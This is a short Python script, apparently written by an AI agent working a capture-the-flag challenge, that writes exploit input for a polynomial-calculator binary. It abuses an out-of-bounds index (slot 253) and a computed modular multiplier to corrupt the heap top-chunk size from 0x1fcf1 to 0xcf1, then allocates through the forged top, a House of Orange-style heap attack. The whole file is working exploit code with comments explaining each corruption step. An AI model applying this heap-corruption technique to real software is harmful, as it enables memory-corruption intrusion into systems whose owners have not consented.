#!/usr/bin/env python3
from pathlib import Path

MOD = 0x88000001
OLD_TOP = 0x1fcf1
TARGET = 0xcf1
C = (TARGET * pow(OLD_TOP, -1, MOD)) % MOD

out = []

def add_poly(idx, deg, coeff):
    out.extend(["1", str(idx), str(deg)])
    for i in range(deg + 1):
        out.append(str(coeff if i == 0 else 0))

def mul(a, b):
    out.extend(["2", str(a), str(b)])

# Build len(idx0)=0xf0 for OOB slot 253 low-byte retargeting.
add_poly(0, 15, 1)
add_poly(2, 16, 1)
for _ in range(14):
    mul(2, 0)

# Constant that transforms old top size 0x1fcf1 into page-aligned 0xcf1.
add_poly(1, 0, C)

# Fill so OOB 253 gets chunk ending in 0x10.
for idx in [3, 4, 5, 6]:
    add_poly(idx, 0, 1)

mul(0, 253)  # ptr253 -> chunk+0xe0
mul(1, 253)  # top size -> 0xcf1

# Allocate through fake top until sysmalloc jumps to the real program break.
for idx in range(7, 22):
    add_poly(idx, 0, 1)

out.append("5")
Path("/work/solve/attempt-codex-01/orange_probe.in").write_text("\n".join(out) + "\n")
print(f"multiplier={C:#x}")
